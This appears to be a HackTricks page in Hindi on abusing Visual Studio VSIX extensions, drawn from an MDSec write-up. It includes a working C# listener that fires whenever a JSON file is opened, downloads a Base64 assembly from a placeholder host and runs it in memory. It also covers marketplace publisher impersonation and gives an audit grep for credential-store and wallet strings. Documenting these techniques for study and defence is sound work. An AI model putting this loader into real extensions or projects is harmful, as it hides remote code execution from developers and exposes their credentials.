# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Visual Studio VSIX एक्सटेंशन का दुरुपयोग

{{#include ../banners/hacktricks-training.md}}

Visual Studio एक्सटेंशन नियमित एडिटर गतिविधि को लॉग-ऑन उपयोगकर्ता की पहचान के तहत कोड निष्पादन में बदल सकता है। कोई दुर्भावनापूर्ण VSIX, मिलते-जुलते नाम वाला प्रकाशक, या एक्सटेंशन का हैक किया गया अपडेट सामान्य इंस्टॉलेशन चैनलों के ज़रिए उस उपयोगकर्ता तक पहुँच सकता है। व्यवस्थापक प्रॉम्प्ट के साथ इंस्टॉलेशन एक सहमति-आधारित इंस्टॉल मार्ग है, अपने-आप होने वाला विशेषाधिकार एस्केलेशन नहीं।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>निष्पादन मॉडल

क्लासिक VSSDK एक्सटेंशन आम तौर पर `devenv.exe` के अंदर निष्पादित होते हैं। नया `VisualStudio.Extensibility` मॉडल मुख्य रूप से आधुनिक .NET एक्सटेंशन को आउट-ऑफ़-प्रोसेस चलाता है: Visual Studio कॉल को एक समर्पित `Microsoft.ServiceHub.Host.Extensibility` प्रोसेस तक पहुँचाता है, जिससे IDE की स्थिरता अलग रहती है, लेकिन एक्सटेंशन को उपयोगकर्ता की Windows अनुमतियों से **सैंडबॉक्स नहीं किया जाता**। एक्ज़ीक्यूटेबल के सटीक नाम में आर्किटेक्चर का प्रत्यय शामिल हो सकता है, जैसे `ServiceHub.Host.Extensibility.arm64.exe`।<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>सामान्य एडिटर गतिविधि पर ट्रिगर होना

केवल एक स्पष्ट रूप से दिखाई देने वाला मेनू कमांड देने के बजाय, कोई एक्सटेंशन `ITextViewOpenClosedListener` लागू कर सकता है। इसका `TextViewOpenedAsync` कॉलबैक मेल खाने वाले दस्तावेज़ों के लिए शुरू होता है, जबकि `TextViewExtensionConfiguration.AppliesTo` सक्रियण को JSON जैसे सामान्य प्रकार तक सीमित कर सकता है। कोई वास्तविक फ़ॉर्मैटर या लिंटर अपना घोषित काम करते हुए भी, फ़ाइल खोलने के साइड इफ़ेक्ट के रूप में दूसरी कार्रवाई चला सकता है।<sup>[[1]](#references)[[3]](#references)</sup>

नीचे दिया गया संक्षिप्त पैटर्न निष्पादन के महत्वपूर्ण बिंदु दिखाता है; स्पष्टता के लिए इसमें वैध फ़ॉर्मैटर और त्रुटि प्रबंधन शामिल नहीं हैं।<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>इवेंट-ट्रिगर वाला इन-मेमोरी प्रबंधित असेंबली लोडर</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

यह chain Base64 text डाउनलोड करती है, उसे assembly bytes में decode करती है, उसे एक collectible `AssemblyLoadContext` के ज़रिए `MemoryStream` से load करती है, reflected `EntryPoint` को बिना parameters के या `string[]` के साथ invoke करती है, asynchronous entry points का इंतज़ार करती है, और context को unload करती है। दूसरा stage disk पर नहीं लिखा जाता, हालाँकि VSIX और primary extension DLL disk artefacts बने रहते हैं। Base64 कोई authenticity या confidentiality प्रदान नहीं करता; HTTP का उपयोग करने से on-path attacker द्वारा response बदले जाने की भी अनुमति मिलती है।<sup>[[1]](#references)</sup>

Operational variations में सभी exceptions को suppress करना शामिल है, ताकि staging विफल होने पर भी advertised feature जारी रहे, या edits के बाद trigger करने के लिए `ITextViewChangedListener` का उपयोग करना शामिल है। Code extension host में execute होता है और उस user के लिए उपलब्ध managed APIs, P/Invoke, files, credentials और child processes का उपयोग कर सकता है।<sup>[[1]](#references)</sup>

Native plugin autoloading पर आधारित एक संबंधित editor-specific execution surface के लिए, देखें:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Marketplace और delivery trust का दुरुपयोग

एक VSIX सीधे साझा की गई/phished file के रूप में, web Marketplace से, या Visual Studio के embedded Marketplace browser के ज़रिए आ सकता है। Publisher registration, जो मुख्य रूप से uniqueness और reserved-word list लागू करता है, ऐसे publisher identities की अनुमति दे सकता है जो देखने में किसी और जैसी लगें; पहले से trusted publisher या extension से समझौता करना और भी प्रभावी होता है, क्योंकि उसे पहले से install किए हुए user base का लाभ मिलता है। Marketplace installation Visual Studio Installer को invoke करता है और डाउनलोड किए गए VSIX को अस्थायी रूप से `%LOCALAPPDATA%\Temp` के अंतर्गत रखता है; `payload.vsix` का उपयोग वैध रूप से भी किया जाता है, इसलिए केवल filename कोई संकेतक नहीं है।<sup>[[1]](#references)</sup>

MDSec ने ऐसा कोई Visual Studio URL protocol नहीं पहचाना जो सीधे extension install करता हो। Operator को फिर भी user से VSIX install/trust करवाना होगा, या किसी मौजूदा extension के distribution path से समझौता करना होगा। `AllUsers` package Visual Studio installation folder के अंतर्गत install होता है और elevation का अनुरोध कर सकता है, लेकिन यह सामान्य सहमति-आधारित installer behavior है, administrator या SYSTEM तक पहुँचने का कोई automatic रास्ता नहीं।<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>बड़े पैमाने पर static auditing

VSIX packages आम तौर पर ZIP containers होते हैं, इसलिए एक सुरक्षित marketplace-review pipeline packages की सूची बना सकती है, उन्हें **extension code load किए बिना** unpack कर सकती है, manifests parse कर सकती है, executable surfaces की पहचान कर सकती है, और managed assemblies को `ilspycmd` से decompile कर सकती है। आम bundled dependencies को हटाने के बाद extension के अपने assemblies को प्राथमिकता दें, फिर credential-store strings को behavioral clusters के साथ correlate करें, जैसे file-read के साथ network-send, encode के साथ send, download के साथ execution, credential-manager के साथ network access, या screenshot के साथ send।<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

सभी native DLLs, MSBuild targets, scripts, T4 templates और installer payloads की भी सूची बनाएँ; यह न मानें कि हर execution surface managed code है। संदिग्ध व्यवहार की तुलना manifest में बताए गए उद्देश्य से करें; telemetry और वैध updaters, data exfiltration या staging जैसे लग सकते हैं। केवल static समीक्षा करने से packed, obfuscated, dynamically resolved और dormant code छूट जाता है, और केवल नवीनतम version की समीक्षा करने से दुर्भावनापूर्ण ऐतिहासिक releases छूट जाते हैं।<sup>[[1]](#references)</sup>

VS Code एक अलग extension host और manifest का उपयोग करता है। ऐसी writable share के लिए जो स्वचालित VS Code extension install को फ़ीड करती है, [VS Code extension drop-share execution](vscode-extension-abuse.md) देखें।

एक अलग project-load attack, VSIX install किए बिना दुर्भावनापूर्ण [MSBuild `GetFrameworkPaths` target](visual-studio-project-msbuild-execution.md) को execute कर सकता है।<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [MDSec - Visual Studio Extensions पर पुनर्विचार](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - VisualStudio.Extensibility के बारे में](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - VSIX पैकेज की संरचना](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - ilspycmd .NET टूल](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Blinder Tunnel अभियान ने इराकी अवसंरचना को निशाना बनाया](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
